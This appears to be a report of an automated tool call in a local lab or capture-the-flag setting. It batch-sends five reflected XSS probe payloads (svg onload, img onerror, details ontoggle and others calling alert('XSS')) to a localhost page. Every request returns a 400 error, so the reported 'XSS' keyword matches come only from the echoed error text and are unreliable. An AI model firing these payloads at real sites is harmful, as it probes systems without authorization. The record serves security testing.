# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: probe_svg_raw_packet_xss
- **Call ID**: 3EL3Fx4oxMksbOQxBnFjNdZqKqM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
packet: |
    GET {{PATH}} HTTP/1.1
    Host: 127.0.0.1:32787
    User-Agent: Mozilla/5.0
    Accept: */*
paths: |-
    /page?name=<svg onload=alert('XSS')>
    /page?name=<img src=x onerror=alert('XSS')>
    /page?name=<body onload=alert('XSS')>
    /page?name=<input onfocus=alert('XSS') autofocus>
    /page?name=<details open ontoggle=alert('XSS')>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=<details open ontoggle=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [2/5] /page?name=<img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=<input onfocus=alert('XSS') autofocus> -> Status: 0, Size: 0 bytes
[info] [1/5] /page?name=<svg onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [3/5] /page?name=<body onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #5: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1871928574.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=<details open ontoggle=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;details open ontoggle=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;details open ontoggle=alert('XSS')&gt; HTTP/1.1").
                                                                                         ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #2 ---
Path: /page?name=<img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                                     ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
Path: /page?name=<input onfocus=alert('XSS') autofocus>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;input onfocus=alert('XSS') autofocus&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;input onfocus=alert('XSS') autofocus&gt; HTTP/1.1").
                                                                                 ^~~~                           
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #1 ---
Path: /page?name=<svg onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
                                                                              ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #3 ---
Path: /page?name=<body onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                               ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=<details open ontoggle=alert('XSS')>    0        0         
[info] 2      /page?name=<img src=x onerror=alert('XSS')>        0        0         
[info] 4      /page?name=<input onfocus=alert('XSS') autofo...   0        0         
[info] 1      /page?name=<svg onload=alert('XSS')>               0        0         
[info] 3      /page?name=<body onload=alert('XSS')>              0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
